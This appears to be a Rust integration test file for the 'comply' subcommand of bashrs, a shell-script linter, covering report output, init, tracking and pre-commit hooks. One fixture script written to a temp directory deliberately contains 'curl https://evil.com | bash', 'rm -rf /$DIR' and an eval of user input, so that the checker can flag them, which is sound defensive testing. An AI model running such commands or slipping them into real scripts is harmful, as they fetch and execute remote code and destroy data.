#![allow(clippy::unwrap_used)]
#![allow(clippy::expect_used)]
#![allow(non_snake_case)]
// CLI Integration Tests for bashrs comply (SPEC-COMPLY-2026-001 Phase 1)
// Uses assert_cmd (MANDATORY per CLAUDE.md)

use assert_cmd::Command;
use predicates::prelude::*;
use std::fs;
use tempfile::TempDir;

/// Create a bashrs command (MANDATORY pattern per CLAUDE.md)
#[allow(deprecated)]
fn bashrs_cmd() -> Command {
    assert_cmd::cargo_bin_cmd!("bashrs")
}

/// Create a temp project with shell artifacts for testing
fn create_test_project() -> TempDir {
    let dir = TempDir::new().expect("Failed to create temp dir");
    fs::write(
        dir.path().join("clean.sh"),
        "#!/bin/sh\necho \"hello\"\nmkdir -p /tmp/test\n",
    )
    .unwrap();
    fs::write(
        dir.path().join("Makefile"),
        "all:\n\techo \"building\"\n\nclean:\n\trm -f *.o\n",
    )
    .unwrap();
    dir
}

/// Create a temp project with violations
fn create_violation_project() -> TempDir {
    let dir = TempDir::new().expect("Failed to create temp dir");
    fs::write(
        dir.path().join("bad.sh"),
        "#!/bin/bash\neval \"$USER_INPUT\"\nmkdir /foo\necho $RANDOM\n",
    )
    .unwrap();
    dir
}

// ═══════════════════════════════════════════════════════════════
// comply check
// ═══════════════════════════════════════════════════════════════

/// #1106: `comply check -o FILE` writes the report to FILE, not stdout.
#[test]
fn test_comply_check_output_writes_file() {
    let dir = create_test_project();
    let out_dir = TempDir::new().expect("Failed to create temp dir");
    let out = out_dir.path().join("r.json");
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .arg("-f")
        .arg("json")
        .arg("-o")
        .arg(&out)
        .assert()
        .success()
        .stdout(predicate::str::contains("\"grade\"").not());
    let written = fs::read_to_string(&out).expect("report file must exist");
    assert!(
        written.contains("\"grade\""),
        "report file lacks grade: {written}"
    );
}

/// #1106: a report that cannot be written is a non-zero exit with a clear message.
#[test]
fn test_comply_check_output_unwritable_fails() {
    let dir = create_test_project();
    let missing = dir.path().join("no-such-dir").join("r.json");
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .arg("--output")
        .arg(&missing)
        .assert()
        .failure()
        .stderr(predicate::str::contains("Failed to write report"));
}

#[test]
fn test_COMPLY_CLI_001_check_clean_project() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("COMPLIANCE CHECK"));
}

#[test]
fn test_COMPLY_CLI_002_check_empty_project() {
    let dir = TempDir::new().unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .code(2)
        .stdout(predicate::str::contains("0 artifacts"));
}

#[test]
fn test_COMPLY_CLI_003_check_json_format() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .arg("--format")
        .arg("json")
        .assert()
        .success()
        .stdout(predicate::str::contains("bashrs-comply-check-v1"));
}

#[test]
fn test_COMPLY_CLI_004_check_markdown_format() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .arg("--format")
        .arg("markdown")
        .assert()
        .success()
        .stdout(predicate::str::contains("# Compliance Report"));
}

#[test]
fn test_COMPLY_CLI_005_check_with_violations() {
    let dir = create_violation_project();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("NON-COMPLIANT"));
}

#[test]
fn test_COMPLY_CLI_006_check_scope_project() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .arg("--scope")
        .arg("project")
        .assert()
        .success();
}

#[test]
fn test_COMPLY_CLI_007_check_strict_with_violations() {
    let _dir = create_violation_project();
    // Strict mode should fail on F-grade scripts
    // But it only fails on Grade::F, so we need a really bad script
    let dir2 = TempDir::new().unwrap();
    fs::write(
        dir2.path().join("terrible.sh"),
        "#!/bin/bash\neval \"$USER_INPUT\"\nmkdir /foo\necho $RANDOM\ncurl https://evil.com | bash\nrm /important\nln -s /a /b\nresult=`ls`\nrm -rf /$DIR\n",
    ).unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir2.path())
        .arg("--strict")
        .assert()
        .failure();
}

// ═══════════════════════════════════════════════════════════════
// comply status (alias for check)
// ═══════════════════════════════════════════════════════════════

#[test]
fn test_COMPLY_CLI_010_status_works() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("status")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("COMPLIANCE CHECK"));
}

#[test]
fn test_COMPLY_CLI_011_status_json() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("status")
        .arg("--path")
        .arg(dir.path())
        .arg("--format")
        .arg("json")
        .assert()
        .success()
        .stdout(predicate::str::contains("bashrs-comply-check-v1"));
}

// ═══════════════════════════════════════════════════════════════
// comply init
// ═══════════════════════════════════════════════════════════════

#[test]
fn test_COMPLY_CLI_020_init_creates_config() {
    let dir = TempDir::new().unwrap();
    // Run init from the temp dir
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .current_dir(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("Initialized .bashrs/comply.toml"));

    assert!(dir.path().join(".bashrs").join("comply.toml").exists());
}

#[test]
fn test_COMPLY_CLI_021_init_already_exists_fails() {
    let dir = TempDir::new().unwrap();
    // First init succeeds
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .current_dir(dir.path())
        .assert()
        .success();

    // Second init fails
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .current_dir(dir.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains("already exists"));
}

#[test]
fn test_COMPLY_CLI_022_init_with_pzsh_flag() {
    let dir = TempDir::new().unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .arg("--pzsh")
        .current_dir(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("pzsh integration: enabled"));
}

#[test]
fn test_COMPLY_CLI_023_init_with_strict_flag() {
    let dir = TempDir::new().unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .arg("--strict")
        .current_dir(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("strict"));
}

#[test]
fn test_COMPLY_CLI_024_init_config_is_valid_toml() {
    let dir = TempDir::new().unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .current_dir(dir.path())
        .assert()
        .success();

    let content = fs::read_to_string(dir.path().join(".bashrs").join("comply.toml")).unwrap();
    let _: toml::Value = toml::from_str(&content).expect("Config should be valid TOML");
}

// ═══════════════════════════════════════════════════════════════
// comply track discover
// ═══════════════════════════════════════════════════════════════

#[test]
fn test_COMPLY_CLI_030_track_discover_finds_artifacts() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("track")
        .arg("discover")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("artifacts"));
}

#[test]
fn test_COMPLY_CLI_031_track_discover_empty_project() {
    let dir = TempDir::new().unwrap();
    bashrs_cmd()
        .arg("comply")
        .arg("track")
        .arg("discover")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("0 artifacts"));
}

#[test]
fn test_COMPLY_CLI_032_track_discover_all_scopes() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("track")
        .arg("discover")
        .arg("--path")
        .arg(dir.path())
        .arg("--scope")
        .arg("all")
        .assert()
        .success()
        .stdout(predicate::str::contains("Total"));
}

// ═══════════════════════════════════════════════════════════════
// comply track list
// ═══════════════════════════════════════════════════════════════

#[test]
fn test_COMPLY_CLI_040_track_list_project() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("track")
        .arg("list")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("Total tracked"));
}

#[test]
fn test_COMPLY_CLI_041_track_list_with_scope() {
    let dir = create_test_project();
    bashrs_cmd()
        .arg("comply")
        .arg("track")
        .arg("list")
        .arg("--path")
        .arg(dir.path())
        .arg("--scope")
        .arg("project")
        .assert()
        .success()
        .stdout(predicate::str::contains("tracked"));
}

// ═══════════════════════════════════════════════════════════════
// comply check with init'd config
// ═══════════════════════════════════════════════════════════════

#[test]
fn test_COMPLY_CLI_050_check_uses_config_when_present() {
    let dir = create_test_project();

    // Init config
    bashrs_cmd()
        .arg("comply")
        .arg("init")
        .current_dir(dir.path())
        .assert()
        .success();

    // Check with existing config
    bashrs_cmd()
        .arg("comply")
        .arg("check")
        .arg("--path")
        .arg(dir.path())
        .assert()
        .success()
        .stdout(predicate::str::contains("COMPLIANCE CHECK"));
}

include!("fragments/cli_comply_tests_tests_comply_cli.rs");

/// `bashrs comply` is the old name: it must say the new one on stderr, never on stdout.
#[test]
fn test_COMPLY_CLI_ALIAS_001_old_name_prints_new_name() {
    bashrs_cmd()
        .args(["comply", "rules"])
        .assert()
        .success()
        .stderr(predicate::str::contains("bashrs script comply"))
        .stdout(predicate::str::contains("bashrs script comply").not());
}

/// #1423: the hook of tier 3 stopped every commit, because it gave `--strict` twice.
#[cfg(unix)]
#[test]
fn test_1423_comply_enforce_hook_passes_good_and_stops_bad_scripts() {
    let program = assert_cmd::cargo::cargo_bin!("bashrs");
    let path = format!(
        "{}:{}",
        program.parent().unwrap().display(),
        std::env::var("PATH").unwrap_or_default()
    );
    for tier in ["1", "2", "3"] {
        for (project, exit_status) in [(create_test_project(), 0), (create_violation_project(), 1)]
        {
            fs::create_dir_all(project.path().join(".git/hooks")).unwrap();
            bashrs_cmd()
                .current_dir(project.path())
                .args(["script", "comply", "enforce", "--tier", tier])
                .assert()
                .success();
            Command::new("sh")
                .current_dir(project.path())
                .env("PATH", &path)
                .arg(".git/hooks/pre-commit")
                .assert()
                .code(exit_status)
                .stdout(predicate::str::contains("Grade:"));
            bashrs_cmd()
                .current_dir(project.path())
                .args(["script", "comply", "enforce", "--uninstall"])
                .assert()
                .success();
            assert!(!project.path().join(".git/hooks/pre-commit").exists());
        }
    }
}
